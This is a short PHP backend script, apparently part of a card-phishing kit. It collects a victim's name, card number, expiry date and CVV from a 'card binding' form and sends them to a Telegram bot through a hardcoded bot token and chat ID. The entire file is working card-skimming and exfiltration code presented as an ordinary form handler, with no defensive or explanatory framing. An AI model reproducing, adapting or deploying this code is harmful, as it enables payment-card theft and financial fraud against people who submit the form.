<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $botToken = '8406811530:AAFqOV8F9qGafKo9jf18suNi3-8NZul6grI';
    $chatId = '7795782744';
    
    $name = filter_input(INPUT_POST, 'name', FILTER_SANITIZE_STRING) ?? 'Не указано';
    $card_number = filter_input(INPUT_POST, 'card_number', FILTER_SANITIZE_STRING) ?? 'Не указано';
    $expiry_date = filter_input(INPUT_POST, 'expiry_date', FILTER_SANITIZE_STRING) ?? 'Не указано';
    $cvv = filter_input(INPUT_POST, 'cvv', FILTER_SANITIZE_STRING) ?? 'Не указано';
    
    $message = "Новая привязка карты:\n";
    $message .= "Имя: $name\n";
    $message .= "Номер карты: $card_number\n";
    $message .= "Срок действия: $expiry_date\n";
    $message .= "CVV: $cvv\n";
    $message .= "Дата: " . date('Y-m-d H:i:s');
    
    $url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=" . urlencode($message);
    
    $response = file_get_contents($url);
    
    if ($response === false) {
        echo json_encode(['success' => false, 'error' => 'Ошибка отправки в Telegram']);
    } else {
        $result = json_decode($response, true);
        if ($result['ok']) {
            echo json_encode(['success' => true, 'message' => 'Данные карты отправлены в Telegram']);
        } else {
            echo json_encode(['success' => false, 'error' => $result['description']]);
        }
    }
} else {
    echo json_encode(['success' => false, 'error' => 'Недопустимый метод запроса']);
}
?>